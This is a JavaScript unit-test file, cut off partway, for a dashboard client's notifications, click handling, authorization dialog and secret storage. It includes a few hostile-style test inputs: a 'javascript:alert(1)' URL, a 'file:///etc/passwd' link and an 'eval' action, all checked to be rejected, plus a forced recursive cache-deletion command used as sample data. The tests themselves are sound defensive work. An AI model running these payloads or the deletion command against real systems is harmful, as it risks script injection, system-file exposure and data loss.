/*
 * @Description: 通知、授权、密钥与动作执行的纯逻辑测试：通知仓库（新通知、已读、未读数、后台不通知）、授权对话框的勾选与提交体、密钥值不进入任何状态、点击返回的各分支决策、规则与动作表单的往返转换
 * @Author: Yohann
 * @Date: 2026-12-24 19:05:00
 * @FilePath: /test/client-notify.test.js
 */
import assert from 'node:assert/strict'
import { afterEach, test } from 'node:test'
import * as api from '../src/client/api.js'
import { createBoardActions } from '../src/client/board/actions.js'
import { clickOutcome } from '../src/client/board/model.js'
import { createHostBridge } from '../src/client/host.js'
import { badgeText, createNotifyStore, normalizeNotification, NOTIFY_KEEP, sortNotifications } from '../src/client/notify.js'
import { authByWhere, authorizeBody, authSubmitPlan, authTitle, authViews, describeWhere, grantedItems, parseWhere, pendingItems, revokeBody, toggleChecked } from '../src/client/overlays/authModel.js'
import { elapsedText, runRows } from '../src/client/overlays/detailModel.js'
import { menuItems } from '../src/client/overlays/menuModel.js'
import {
  actionFormErrors, actionToForm, coerceValue, conditionFormErrors, conditionToForm, emptyActionForm, emptyConditionForm, fieldOptions, formToAction, formToCondition,
  formToRule, headersToText, moveItem, newRuleForm, nextRuleId, ruleFormErrors, ruleToForm, sourceOptions, switchConditionKind, textToHeaders
} from '../src/client/overlays/ruleModel.js'
import { watchM6 } from '../src/client/probe.js'
import { pendingSecretUses, secretUsages } from '../src/client/overlays/secretModel.js'
import { createBoardStore, FILTER_ALL, FILTER_HIDDEN, normalizeEntry } from '../src/client/store.js'
import { validateCondition } from '../src/shared/rules.js'
import { ACTION_TYPES, secretUses } from '../src/shared/spec.js'

// 文案兜底字典按浏览器语言选；固定成中文，断言才不随机器语言变化
Object.defineProperty(globalThis, 'navigator', { value: { language: 'zh-CN' }, configurable: true })

const realFetch = globalThis.fetch
afterEach(() => { globalThis.fetch = realFetch })
const tick = () => new Promise(resolve => setImmediate(resolve))

const note = (id, extra = {}) => ({ id, at: '2026-12-24T10:00:00.000Z', cardId: 'c_1', cardTitle: '服务可用性', title: `通知 ${id}`, level: 'info', read: false, ...extra })

/** 带假接口的通知仓库：服务端的列表放在 remote 里，标已读会真的改它 */
function setupNotify ({ list = [], fail = {}, visible = () => true } = {}) {
  const calls = []
  let remote = list.map(item => ({ ...item }))
  let onVisibility = null
  const fakeApi = {
    listNotifications: async () => {
      calls.push(['list'])
      if (fail.list) throw fail.list
      return { list: remote.map(item => ({ ...item })), unread: remote.filter(item => !item.read).length }
    },
    markNotificationsRead: async body => {
      calls.push(['read', body])
      if (fail.read) throw fail.read
      remote = remote.map(item => (body.all || body.ids?.includes(item.id) ? { ...item, read: true } : item))
      return { unread: remote.filter(item => !item.read).length }
    }
  }
  const store = createNotifyStore({ api: fakeApi, isPageVisible: visible, watchVisibility: listener => { onVisibility = listener; return () => { onVisibility = null } } })
  return { store, calls, setRemote: next => { remote = next }, fireVisibility: () => onVisibility?.(), watching: () => onVisibility !== null }
}

const cardOf = (id, extra = {}) => ({ id, title: `卡片 ${id}`, tags: [], hidden: false, pinned: false, layout: { x: 1, y: 1, w: 3, h: 2 }, sources: [], onClick: { type: 'detail' }, rules: [], view: { type: 'stack', children: [] }, ...extra })
const entryOf = (id, extra, runtime) => normalizeEntry({ card: cardOf(id, extra), runtime })

/** 带假接口的看板操作集：各接口的返回值由 replies 指定，调用记在 calls 里 */
function setupBoard (list, { replies = {}, fail = {}, hostCtx = null, notify } = {}) {
  const calls = []
  const opened = []
  const call = (name, args) => {
    calls.push([name, ...args])
    if (fail[name]) throw fail[name]
    const reply = replies[name]
    return typeof reply === 'function' ? reply(...args) : reply
  }
  const fakeApi = {
    listCards: async () => call('listCards', []) ?? { list: store.getState().list },
    createCard: async () => ({}),
    clickCard: async id => call('clickCard', [id]),
    runAction: async (id, where) => call('runAction', [id, where]),
    authorizeCard: async (id, fingerprints) => call('authorizeCard', [id, fingerprints]),
    revokeCard: async (id, target) => call('revokeCard', [id, target]),
    setSecret: async (id, key, value) => call('setSecret', [id, key, value]),
    clearSecret: async (id, key) => call('clearSecret', [id, key]),
    listRuns: async id => call('listRuns', [id])
  }
  const store = createBoardStore({ api: fakeApi, initial: { status: 'ready', list }, storage: null })
  const host = createHostBridge({ getCtx: () => hostCtx, env: { clipboard: null } })
  const notifyStore = notify ?? setupNotify().store
  const actions = createBoardActions({ store, api: fakeApi, host, notify: notifyStore, env: { open: url => opened.push(url) } })
  return { store, actions, calls, opened, notify: notifyStore, toast: () => store.getState().toast }
}

test('通知的整理：只认带 id 的，时间接受 ISO 字符串与时间戳，级别不认识按一般消息', () => {
  assert.deepEqual(normalizeNotification({ id: 'n1', at: '2026-12-24T10:00:00.000Z', cardId: 'c_1', cardTitle: '服务可用性', title: '构建机超时', body: '连续 3 次', level: 'err', read: true }), {
    id: 'n1', at: Date.parse('2026-12-24T10:00:00.000Z'), cardId: 'c_1', cardTitle: '服务可用性', title: '构建机超时', body: '连续 3 次', level: 'err', read: true
  })
  assert.deepEqual(normalizeNotification({ id: 7, at: 1000, title: { html: '<b>x</b>' }, level: 'fatal', read: 'yes' }), { id: '7', at: 1000, cardId: null, cardTitle: '', title: '', body: '', level: 'info', read: false }, '不是文本的标题不显示，级别不认识按一般消息')
  assert.equal(normalizeNotification({ title: '没有 id' }), null)
  assert.equal(normalizeNotification(null), null)
  assert.equal(normalizeNotification({ id: 'n2', at: '不是时间' }).at, null)

  assert.deepEqual(sortNotifications([{ id: 'a', at: 1 }, { id: 'b', at: 3 }, { id: 'c', at: null }, { id: 'd', at: 3 }]).map(item => item.id), ['b', 'd', 'a', 'c'], '按时间倒序，时间相同保持原来的先后')
  assert.deepEqual([0, 1, 9, 99, 100, 1234, -1, 1.5, '3', null].map(badgeText), ['', '1', '9', '99', '99+', '99+', '', '', '', ''], '0 不显示，超过 99 写成 99+')
})

test('通知仓库：拉取、新通知、未读数与已读', async () => {
  const { store, calls } = setupNotify({ list: [note('n2', { at: '2026-12-24T11:00:00.000Z' }), note('n1', { read: true })] })
  const seen = []
  const arrived = []
  store.subscribe(() => seen.push(store.getUnread()))
  store.onArrival(item => arrived.push(item.id))
  assert.deepEqual(store.getState(), { status: 'idle', error: null, list: [], unread: 0 })

  assert.equal(await store.load(), true)
  assert.equal(store.getState().status, 'ready')
  assert.deepEqual(store.getState().list.map(item => [item.id, item.read]), [['n2', false], ['n1', true]])
  assert.equal(store.getUnread(), 1)
  assert.deepEqual(arrived, [], '拉列表拿到的旧通知不算「新到达」')

  // 新通知排到最前，未读数用宿主给的
  assert.equal(store.applyNew(note('n3', { at: '2026-12-24T12:00:00.000Z', level: 'warn' }), 2), true)
  assert.deepEqual(store.getState().list.map(item => item.id), ['n3', 'n2', 'n1'])
  assert.equal(store.getUnread(), 2)
  assert.deepEqual(arrived, ['n3'])
  // 同一条重复推送（重连后的补发）：更新内容，不重复计数、不再提示
  assert.equal(store.applyNew(note('n3', { at: '2026-12-24T12:00:00.000Z', title: '改了标题' })), false)
  assert.equal(store.getState().list.length, 3)
  assert.equal(store.getState().list[0].title, '改了标题')
  assert.equal(store.getUnread(), 2, '宿主没给未读数时自己数')
  assert.deepEqual(arrived, ['n3'])
  // 不认识的通知：未读数照样可信
  assert.equal(store.applyNew({ title: '没有 id' }, 5), false)
  assert.equal(store.getUnread(), 5)
  store.applyState(2)

  // 标一条已读：先在本地生效，再提交
  const pending = store.markRead(['n3', 'n1', '不存在'])
  assert.equal(store.getUnread(), 1, '乐观更新')
  assert.equal(store.getState().list.find(item => item.id === 'n3').read, true)
  assert.equal(await pending, true)
  assert.deepEqual(calls.at(-1), ['read', { ids: ['n3'] }], '只提交确实未读的那几条')
  assert.equal(await store.markRead(['n3']), true)
  assert.equal(calls.filter(call => call[0] === 'read').length, 1, '已经读过的不再发请求')

  // 全部已读
  assert.equal(await store.markAllRead(), true)
  assert.deepEqual(calls.at(-1), ['read', { all: true }])
  assert.equal(store.getUnread(), 0)
  assert.ok(store.getState().list.every(item => item.read))
  await store.markAllRead()
  assert.equal(calls.filter(call => call[0] === 'read').length, 2, '没有未读时不发请求')
  assert.ok(seen.includes(2) && seen.at(-1) === 0)

  // 超过上限时丢最旧的
  for (let i = 0; i < NOTIFY_KEEP + 5; i++) store.applyNew(note(`x${i}`, { at: 2000000000000 + i }))
  assert.equal(store.getState().list.length, NOTIFY_KEEP)
  assert.equal(store.getState().list[0].id, `x${NOTIFY_KEEP + 4}`)
})

test('通知仓库：别处标了已读（notify.state）、读取失败、标已读失败', async () => {
  const { store, calls, setRemote } = setupNotify({ list: [note('n1'), note('n2')] })
  await store.load()
  // 别处全部已读
  store.applyState(0)
  assert.equal(store.getUnread(), 0)
  assert.ok(store.getState().list.every(item => item.read))
  // 未读数对不上：分不出是哪几条，重新拉
  setRemote([note('n3'), note('n1', { read: true }), note('n2', { read: true })])
  store.applyState(1)
  await tick()
  assert.deepEqual(store.getState().list.map(item => [item.id, item.read]), [['n3', false], ['n1', true], ['n2', true]])
  assert.equal(calls.filter(call => call[0] === 'list').length, 2)
  store.applyState(1)
  await tick()
  assert.equal(calls.filter(call => call[0] === 'list').length, 2, '对得上就不拉')
  store.applyState('3')
  store.applyState(-1)
  assert.equal(store.getUnread(), 1, '不合法的未读数忽略')

  // 首次读取失败：推送攒下的通知与未读数不丢
  const broken = setupNotify({ fail: { list: new api.ApiError('HTTP 404', { kind: 'http', status: 404 }) } })
  broken.store.applyNew(note('p1'), 4)
  assert.equal(await broken.store.load(), false)
  assert.equal(broken.store.getState().status, 'error')
  assert.deepEqual(broken.store.getState().error, { message: 'HTTP 404', kind: 'http', status: 404 })
  assert.equal(broken.store.getUnread(), 4)
  assert.equal(broken.store.getState().list.length, 1)

  // 标已读失败：重新拉一次，把乐观改掉的状态对回来
  const flaky = setupNotify({ list: [note('n1')], fail: { read: new Error('boom') } })
  await flaky.store.load()
  assert.equal(await flaky.store.markRead(['n1']), false)
  assert.equal(flaky.store.getUnread(), 1)
  assert.equal(flaky.store.getState().list[0].read, false)
})

test('通知仓库：标已读之前发出的拉取请求晚一步回来，不会把刚点掉的未读变回来', async () => {
  let release = null
  let remote = [note('n1'), note('n2')]
  const fakeApi = {
    // 第一次拉取被卡住，返回的是标已读之前的快照
    listNotifications: () => {
      const snapshot = { list: remote.map(item => ({ ...item })), unread: remote.filter(item => !item.read).length }
      if (release !== null) return Promise.resolve(snapshot)
      return new Promise(resolve => { release = () => resolve(snapshot) })
    },
    markNotificationsRead: async body => {
      remote = remote.map(item => (body.ids.includes(item.id) ? { ...item, read: true } : item))
      return { unread: remote.filter(item => !item.read).length }
    }
  }
  const store = createNotifyStore({ api: fakeApi, isPageVisible: () => true, watchVisibility: () => () => {} })
  store.applyNew(note('n1'), 1)
  store.applyNew(note('n2'), 2)
  const slow = store.load()
  assert.equal(await store.markRead(['n1']), true)
  assert.equal(store.getUnread(), 1)
  release()
  await slow
  assert.deepEqual(store.getState().list.map(item => [item.id, item.read]), [['n1', true], ['n2', false]], '旧快照里 n1 还是未读，以本地刚标的已读为准')
  assert.equal(store.getUnread(), 1, '未读数也相应扣掉')
  // 之后宿主确认了：照常以宿主为准
  await store.load()
  assert.deepEqual(store.getState().list.map(item => item.read), [true, false])
  assert.equal(store.getUnread(), 1)
})

test('通知仓库：页面在后台时照常记账但不通知订阅者，回到前台一次性补上', () => {
  let visible = false
  const { store, fireVisibility, watching } = setupNotify({ visible: () => visible })
  assert.equal(watching(), false, '没人订阅时不监听页面可见性')
  let renders = 0
  const off = store.subscribe(() => renders++)
  assert.equal(watching(), true)
  store.applyNew(note('n1'), 1)
  store.applyNew(note('n2'), 2)
  assert.equal(store.getUnread(), 2, '状态照常更新')
  assert.equal(renders, 0, '页面不可见时不触发任何渲染')
  visible = true
  fireVisibility()
  assert.equal(renders, 1, '回到前台补一次')
  fireVisibility()
  assert.equal(renders, 1)
  store.applyNew(note('n3'), 3)
  assert.equal(renders, 2)
  off()
  assert.equal(watching(), false)
})

test('点击返回的各分支决策（纯函数）', () => {
  assert.deepEqual(clickOutcome({ client: { type: 'detail' } }), { do: 'detail' })
  assert.deepEqual(clickOutcome({ client: { type: 'link', url: ' https://example.com/a ', target: 'sidebar' } }), { do: 'link', url: 'https://example.com/a', target: 'sidebar' })
  assert.deepEqual(clickOutcome({ client: { type: 'link', url: 'https://example.com/a' } }), { do: 'link', url: 'https://example.com/a', target: 'browser' })
  assert.deepEqual(clickOutcome({ client: { type: 'link', url: 'https://example.com/a', target: 'popup' } }).target, 'browser', '不认识的打开位置按系统浏览器')
  assert.deepEqual(clickOutcome({ client: { type: 'link', url: 'javascript:alert(1)' } }), { do: 'invalid', reason: 'link' }, '宿主给的地址同样只放行 http / https')
  assert.deepEqual(clickOutcome({ client: { type: 'link' } }), { do: 'invalid', reason: 'link' })
  assert.deepEqual(clickOutcome({ client: { type: 'eval', code: 'x' } }), { do: 'invalid', reason: 'shape' }, '页面只执行认识的两种动作')
  assert.deepEqual(clickOutcome({ ok: true, message: '已发送', status: 200 }), { do: 'result', ok: true, message: '已发送' })
  assert.deepEqual(clickOutcome({ ok: false, message: '退出码 1' }), { do: 'result', ok: false, message: '退出码 1' })
  assert.deepEqual(clickOutcome({ ok: false, pending: true, message: '待授权' }), { do: 'auth', message: '待授权' })
  assert.deepEqual(clickOutcome({ pending: true, client: { type: 'link', url: 'https://example.com' } }), { do: 'auth', message: '' }, '待授权优先：没授权的动作不在页面上执行')
  const session = { sessionId: 's1', sent: true, draft: '', workspaceId: 'w1', cwd: 'D:/x' }
  assert.deepEqual(clickOutcome({ ok: true, message: '会话已创建', sessionId: 's1', session }), { do: 'session', session, message: '会话已创建' })
  for (const odd of [null, undefined, 'ok', [], {}, { ok: 'yes' }, { client: null }]) assert.deepEqual(clickOutcome(odd), { do: 'invalid', reason: 'shape' })
})

test('操作：点击卡片按宿主返回执行 —— 链接（看板里一律新窗口）、宿主端结果、待授权、会话；请求期间防连点', async () => {
  const pendingAuth = [{ kind: 'command', where: 'onClick', value: 'git pull', fingerprint: 'fp1' }]
  const sidebar = []
  const panels = []
  const hostCtx = {
    get: name => ({
      sidebarRight: { openTab: (kind, options) => { sidebar.push([kind, options]) } },
      layout: { selectPanel: id => panels.push(id) },
      uiWorkspace: { openSession: id => panels.push(`session:${id}`) }
    })[name]
  }
  let release = null
  // 只建一次：回复表每次点击都会重新求值，不能让后面的点击把这个 Promise 换掉
  const slow = new Promise(resolve => { release = () => resolve({ ok: true, message: '慢动作完成' }) })
  const replies = {
    clickCard: id => ({
      link: { client: { type: 'link', url: 'https://example.com/a', target: 'browser' } },
      side: { client: { type: 'link', url: 'https://example.com/side', target: 'sidebar' } },
      bad: { client: { type: 'link', url: 'file:///etc/passwd' } },
      hook: { ok: true, message: 'HTTP 200', status: 200 },
      cmd: { ok: false, message: '退出码 1' },
      auth: { ok: false, pending: true, message: '这个命令还没有授权' },
      ask: { ok: true, message: '会话已创建', sessionId: 's9', session: { sessionId: 's9', sent: true, draft: '看看', workspaceId: 'w1', cwd: 'D:/x' } },
      weird: { hello: 'world' },
      slow
    })[id]
  }
  const remote = type => ({ onClick: { type, url: 'https://x', command: 'x', prompt: 'x' } })
  const { store, actions, calls, opened, toast } = setupBoard([
    entryOf('link', remote('link')), entryOf('side', remote('link')), entryOf('bad', remote('link')), entryOf('hook', remote('webhook')), entryOf('cmd', remote('command')),
    entryOf('auth', remote('command'), { pendingAuth }), entryOf('ask', remote('session')), entryOf('weird', remote('notify')), entryOf('slow', remote('webhook'))
  ], { replies, hostCtx })

  assert.equal(await actions.activate('link'), true)
  assert.deepEqual(opened, ['https://example.com/a'], '用宿主展开后的地址，在新窗口打开')

  assert.equal(await actions.activate('side'), true)
  assert.deepEqual(sidebar, [], '看板里即使动作写了 sidebar 也不碰右侧栏：那得先把看板切走')
  assert.deepEqual(panels, [], '不为了开链接切换主区')
  assert.deepEqual(opened, ['https://example.com/a', 'https://example.com/side'], '一律在新窗口打开')

  assert.equal(await actions.activate('bad'), false)
  assert.equal(toast().text, '链接地址不可用，只能打开 http 或 https 地址')
  assert.equal(opened.length, 2)

  assert.equal(await actions.activate('hook'), true)
  assert.equal(toast().text, 'HTTP 200', '宿主端动作显示结果')
  assert.equal(await actions.activate('cmd'), false)
  assert.equal(toast().text, '执行失败：退出码 1')

  assert.equal(await actions.activate('auth'), false)
  assert.deepEqual(store.getState().overlay, { kind: 'auth', id: 'auth' }, '待授权：打开授权对话框')
  store.closeOverlay()

  assert.equal(await actions.activate('ask'), true)
  assert.ok(panels.includes('session:s9'), '宿主开了会话就跳过去')

  assert.equal(await actions.activate('weird'), false)
  assert.equal(toast().text, 'DSH 返回了页面不认识的结果，动作可能没有执行')

  // 防连点：上一次没回来之前再点不重复发；别的卡片不受影响
  const first = actions.activate('slow')
  assert.equal(await actions.activate('slow'), false)
  assert.equal(calls.filter(call => call[0] === 'clickCard' && call[1] === 'slow').length, 1)
  assert.equal(await actions.activate('hook'), true)
  release()
  assert.equal(await first, true)
  assert.equal(toast().text, '慢动作完成')
})

test('操作：右侧栏浏览器不可用时退回新窗口；宿主的会话没发出首条消息时让用户手动复制', async () => {
  const replies = {
    clickCard: id => (id === 'side'
      ? { client: { type: 'link', url: 'https://example.com/side', target: 'sidebar' } }
      : { ok: false, message: '会话已建好，首条消息没发出', sessionId: null, session: { sessionId: null, sent: false, draft: '请看看这张卡片', cwd: 'D:/x', reason: '宿主没有会话服务' } })
  }
  const { store, actions, opened } = setupBoard([entryOf('side', { onClick: { type: 'link', url: 'https://x' } }), entryOf('ask', { onClick: { type: 'session', prompt: 'x' } })], { replies })
  assert.equal(await actions.activate('side'), true)
  assert.deepEqual(opened, ['https://example.com/side'], '宿主没有 sidebarRight 服务：退回新窗口')
  assert.equal(await actions.activate('ask'), false)
  assert.deepEqual(store.getState().overlay, {
    kind: 'aiModify',
    id: 'ask',
    initial: { manual: { notice: 'navManualNoSession', reason: '宿主没有会话服务', draft: '请看看这张卡片', sessionId: null, canOpen: false } }
  })
})

test('操作：卡片上的按钮 —— 按位置请宿主执行；没配动作时是「查看并授权」的入口', async () => {
  const view = { type: 'stack', children: [{ type: 'text', text: 'x' }, { type: 'button', label: '重启', action: { type: 'command', command: 'restart' } }, { type: 'button', label: '查看并授权' }, { type: 'button', label: '详情', action: { type: 'detail' } }] }
  const { store, actions, calls, toast } = setupBoard([
    entryOf('a', { view }),
    entryOf('p', { view }, { pendingAuth: [{ kind: 'command', where: 'view.children.1.action', value: 'restart', fingerprint: 'fp' }] })
  ], { replies: { runAction: (id, where) => (id === 'p' ? { ok: false, pending: true, message: '待授权' } : { ok: true, message: `已执行 ${where}` }) } })

  assert.equal(await actions.pressButton('a', 1), true)
  assert.deepEqual(calls, [['runAction', 'a', 'view.children.1.action']])
  assert.equal(toast().text, '已执行 view.children.1.action')
  assert.equal(store.getState().overlay, null, '按钮不算点击卡片：不会打开详情')

  assert.equal(await actions.pressButton('a', 2), false)
  assert.equal(toast().text, '这个按钮还没有设置动作，可以用「让 AI 修改」加上')
  assert.equal(calls.length, 1, '没配动作的按钮不请求宿主')
  assert.equal(await actions.pressButton('a', 3), true)
  assert.deepEqual(store.getState().overlay, { kind: 'detail', id: 'a' })
  store.closeOverlay()
  assert.equal(await actions.pressButton('a', 9), false)
  assert.equal(await actions.pressButton('不存在', 0), false)

  assert.equal(await actions.pressButton('p', 2), false)
  assert.deepEqual(store.getState().overlay, { kind: 'auth', id: 'p' }, '卡片有内容等着授权时，没配动作的按钮打开授权对话框')
  store.closeOverlay()
  assert.equal(await actions.pressButton('p', 1), false)
  assert.deepEqual(store.getState().overlay, { kind: 'auth', id: 'p' }, '宿主说待授权：打开授权对话框')
})

test('授权：待授权 / 已授权项、位置说明、勾选与提交体', () => {
  const card = cardOf('c', {
    title: '清理构建缓存',
    sources: [{ id: 'main', type: 'command', config: { command: 'df -h', cwd: 'D:\\build', timeoutMs: 30000 }, schedule: { mode: 'times', times: [{ days: 'daily', at: '03:00' }] } }, { id: 'log', type: 'file', config: { path: 'D:\\logs\\app.log' }, schedule: { mode: 'manual' } }],
    onClick: { type: 'command', command: 'git pull', cwd: 'D:\\repo' },
    rules: [{ id: 'r1', when: { changed: 'main.x' }, actions: [{ type: 'notify', title: 'x' }, { type: 'webhook', url: 'https://hooks.example.com/x' }], cooldownMin: 1 }, { id: 'mail', when: { changed: 'main.y' }, actions: [{ type: 'email', to: ['a@x.com', 'b@x.com'], subject: 's', text: 't' }], cooldownMin: 1 }],
    view: { type: 'stack', children: [{ type: 'button', label: '重启', action: { type: 'command', command: 'restart' } }] }
  })
  const longCommand = `Remove-Item 'D:\\build\\.cache' -Recurse -Force\n${'x'.repeat(5000)}`
  const runtime = {
    pendingAuth: [
      { kind: 'command', where: 'sources.main', value: longCommand, fingerprint: 'fp_src' },
      { kind: 'file', where: 'sources.log', value: 'D:\\logs\\app.log', fingerprint: 'fp_file' },
      { kind: 'webhook', where: 'rules.r1.actions.1', value: 'https://hooks.example.com/x', fingerprint: 'fp_hook' },
      { kind: 'email', where: 'rules.mail.actions.0', value: 'a@x.com,b@x.com', fingerprint: 'fp_mail' },
      { kind: 'command', where: 'view.children.0.action', value: 'restart', fingerprint: 'fp_btn' },
      { where: '' },
      null
    ],
    authorized: [{ kind: 'command', where: 'onClick', value: 'git pull\nD:\\repo', fingerprint: 'fp_click', grantedAt: '2026-12-24T03:00:00.000Z' }]
  }
  assert.equal(pendingItems(runtime).length, 5, '没有位置的项丢弃')
  assert.deepEqual(grantedItems(runtime), [{ kind: 'command', where: 'onClick', value: 'git pull\nD:\\repo', fingerprint: 'fp_click' }])
  assert.deepEqual(grantedItems({ pendingAuth: [] }), [], '宿主没说已授权就不推算')

  assert.deepEqual(parseWhere('rules.r-1.x.actions.12'), { scope: 'rule', ruleId: 'r-1.x', index: 12 })
  assert.deepEqual(parseWhere('weird.path'), { scope: 'other' })
  assert.deepEqual(['sources.main', 'onClick', 'rules.r1.actions.1', 'rules.mail.actions.0', 'rules.gone.actions.2', 'view.children.0.action', 'view.children.7.action', 'weird.path'].map(where => describeWhere(where, card)), [
    '数据源 main', '点击卡片时', '第 1 条告警规则的第 2 个动作', '第 2 条告警规则的第 1 个动作', '告警规则 gone 的第 3 个动作', '卡片上的按钮「重启」', '卡片上的第 8 个组件（按钮）', 'weird.path'
  ])

  const views = authViews(card, runtime)
  assert.deepEqual(views.map(view => [view.kindText, view.whereText, view.danger]), [
    ['本机命令', '数据源 main', true], ['本地文件', '数据源 log', false], ['Webhook 地址', '第 1 条告警规则的第 2 个动作', false], ['邮件收件人', '第 2 条告警规则的第 1 个动作', false], ['本机命令', '卡片上的按钮「重启」', true]
  ])
  assert.equal(views[0].value, longCommand, '内容完整保留，不截断')
  assert.deepEqual(views[0].details, [{ label: '工作目录', text: 'D:\\build', mono: true }, { label: '超时', text: '30 秒后中止' }, { label: '执行计划', text: '每天 03:00' }])
  assert.deepEqual(views[1].details, [{ label: '执行计划', text: '仅手动刷新' }])
  assert.equal(authTitle(views, '清理构建缓存'), '「清理构建缓存」有 5 项内容等待授权')
  assert.equal(authTitle([views[0]], '清理构建缓存'), '允许这张卡片执行本机命令？')
  assert.equal(authTitle([views[2]], 'x'), '允许这张卡片向这个 Webhook 地址发送请求？')

  // 勾选与提交体：对话框只有一个提交按钮，它写的和它提交的是同一批内容
  let checked = views.map(view => view.key)
  assert.deepEqual(checked, ['fp_src', 'fp_file', 'fp_hook', 'fp_mail', 'fp_btn'])
  let plan = authSubmitPlan(views, checked)
  assert.deepEqual(plan, { label: 'authAll', n: 5, disabled: false, keys: checked }, '全勾着：按钮叫「全部授权」')
  assert.deepEqual(authorizeBody(views, plan.keys), { fingerprints: ['fp_src', 'fp_file', 'fp_hook', 'fp_mail', 'fp_btn'] }, '「全部授权」提交的也是逐项的指纹，而不是笼统的 all')
  checked = toggleChecked(checked, 'fp_src')
  checked = toggleChecked(checked, 'fp_btn')
  plan = authSubmitPlan(views, checked)
  assert.deepEqual([plan.label, plan.n, plan.disabled], ['authSelected', 3, false], '取消勾选过：按钮改叫「授权所选（3）」，界面上不再有「全部授权」')
  const body = authorizeBody(views, plan.keys)
  assert.deepEqual(body, { fingerprints: ['fp_file', 'fp_hook', 'fp_mail'] }, '只提交勾选的指纹')
  assert.equal(body.fingerprints.includes('fp_src') || body.fingerprints.includes('fp_btn'), false, '取消勾选的两条本机命令不在提交体里')
  checked = toggleChecked(checked, 'fp_src')
  assert.deepEqual(authorizeBody(views, checked).fingerprints, ['fp_src', 'fp_file', 'fp_hook', 'fp_mail'], '提交顺序与显示顺序一致')
  assert.equal(authorizeBody(views, []), null)
  assert.deepEqual(authSubmitPlan(views, []), { label: 'authSelected', n: 0, disabled: true, keys: [] }, '一项都没勾：按钮不可用')
  assert.deepEqual(authSubmitPlan(views, ['fp_file', '对话框打开之后才冒出来、不在列表里的']).keys, ['fp_file'], '只认眼前列着的内容')
  // 只有一项时没有勾选框：提交的就是眼前这一项，哪怕它是打开之后才换成的新内容（不在最初的勾选里）
  assert.deepEqual(authSubmitPlan([views[2]], []), { label: 'authOne', n: 1, disabled: false, keys: ['fp_hook'] })
  // 任何写法都得不到笼统的「全部」：页面从不提交 'all'
  assert.equal(authorizeBody(views, 'all'), null)
  // 宿主没给指纹（版本较旧）：没法逐项指认，不提交，由对话框提示重试
  const legacy = authViews(card, { pendingAuth: [{ kind: 'command', where: 'onClick', value: 'a' }, { kind: 'file', where: 'sources.log', value: 'b' }] })
  assert.equal(authorizeBody(legacy, authSubmitPlan(legacy, legacy.map(view => view.key)).keys), null)
  assert.equal(authorizeBody(legacy, [legacy[0].key]), null)
  assert.notEqual(legacy[0].key, legacy[1].key)

  assert.deepEqual(revokeBody({ where: 'onClick', fingerprint: 'fp_click' }), { fingerprint: 'fp_click' })
  assert.deepEqual(revokeBody({ where: 'onClick', fingerprint: '' }), { where: 'onClick' })

  const map = authByWhere({ ...runtime, pendingAuth: [...runtime.pendingAuth, { kind: 'command', where: 'onClick', value: 'git pull --rebase', fingerprint: 'fp_new' }] })
  assert.equal(map.get('sources.main').state, 'pending')
  assert.equal(map.get('onClick').state, 'pending', '同一位置内容刚改过：以待授权为准')
  assert.equal(authByWhere(runtime).get('onClick').state, 'granted')
  assert.equal(authByWhere(undefined).size, 0)

  // 菜单：有待授权内容时最前面多一项
  const items = menuItems(card, runtime)
  assert.deepEqual([items[0].key, items[0].label, items[0].params, items[1].separator], ['auth', 'menuAuth', { n: 7 }, true])
  assert.equal(menuItems(card, { pendingAuth: [] })[0].key, 'refresh')
})

test('操作：授权、撤销、打开授权对话框', async () => {
  const pendingAuth = [{ kind: 'command', where: 'onClick', value: 'git pull', fingerprint: 'fp1' }, { kind: 'webhook', where: 'rules.r1.actions.0', value: 'https://x', fingerprint: 'fp2' }]
  const { store, actions, calls, toast } = setupBoard([entryOf('a', {}, { pendingAuth, secrets: { token: true } }), entryOf('b')], {
    replies: {
      authorizeCard: (id, fingerprints) => ({ runtime: { data: {}, status: {}, history: {}, pendingAuth: pendingAuth.filter(item => !fingerprints.includes(item.fingerprint)), authorized: pendingAuth.filter(item => fingerprints.includes(item.fingerprint)), secrets: { token: true }, rules: {} } }),
      revokeCard: () => ({ runtime: { data: {}, status: {}, history: {}, pendingAuth, authorized: [], secrets: { token: true }, rules: {} } })
    }
  })
  assert.equal(actions.openAuth('b'), false, '没有待授权内容的卡片不打开对话框')
  assert.equal(actions.openAuth('不存在'), false)
  assert.equal(actions.openAuth('a'), true)
  assert.deepEqual(store.getState().overlay, { kind: 'auth', id: 'a' })

  assert.deepEqual(await actions.authorize('a', { fingerprints: ['fp1'] }), { ok: true })
  assert.deepEqual(calls.at(-1), ['authorizeCard', 'a', ['fp1']])
  assert.deepEqual(store.getEntry('a').runtime.pendingAuth.map(item => item.fingerprint), ['fp2'], '用宿主返回的运行时信息更新这张卡片')
  assert.deepEqual(store.getEntry('a').runtime.authorized.map(item => item.fingerprint), ['fp1'])
  assert.equal(toast().text, '已授权，之后按计划自动执行')

  assert.equal(await actions.revokeAuth('a', { where: 'onClick', fingerprint: 'fp1' }), true)
  assert.deepEqual(calls.at(-1), ['revokeCard', 'a', { fingerprint: 'fp1' }])
  assert.equal(store.getEntry('a').runtime.pendingAuth.length, 2)
  assert.equal(toast().text, '已撤销授权')

  const broken = setupBoard([entryOf('a', {}, { pendingAuth })], { fail: { authorizeCard: new api.ApiError('指纹已过期', { kind: 'api', status: 409 }), revokeCard: new Error('boom') } })
  assert.deepEqual(await broken.actions.authorize('a', { fingerprints: ['fp1'] }), { ok: false, message: '指纹已过期' })
  assert.equal(await broken.actions.revokeAuth('a', { where: 'onClick', fingerprint: '' }), false)
  assert.deepEqual(broken.calls.at(-1), ['revokeCard', 'a', { where: 'onClick' }])
  assert.equal(broken.toast().text, '撤销授权失败：boom')
})

test('密钥：值只放在那一次请求体里，不进仓库状态、轻提示、探测上报与 localStorage', async () => {
  const SECRET = 's3cr3t-值-不该出现在任何地方'
  const bodies = []
  const hellos = []
  globalThis.fetch = async (url, init) => {
    const body = init.body === undefined ? undefined : JSON.parse(init.body)
    if (String(url).endsWith('/dev/client-hello')) hellos.push(init.body)
    else bodies.push({ url, method: init.method, type: init.headers?.['content-type'], body })
    return { status: 200, json: async () => ({ code: 0, msg: 'success', data: {} }) }
  }
  // 接口封装：路径、方法、请求体
  await api.setSecret('c 1', 'api/key', SECRET)
  await api.setSecret('c_1', 'token', SECRET, ['fp_a', 'fp_b'])
  await api.clearSecret('c_1', 'token')
  const base = '/api/dsh-magic-cards'
  assert.deepEqual(bodies, [
    // confirm 是页面展示过的待确认密钥使用项的指纹：不给就是空数组，宿主只保存不授权
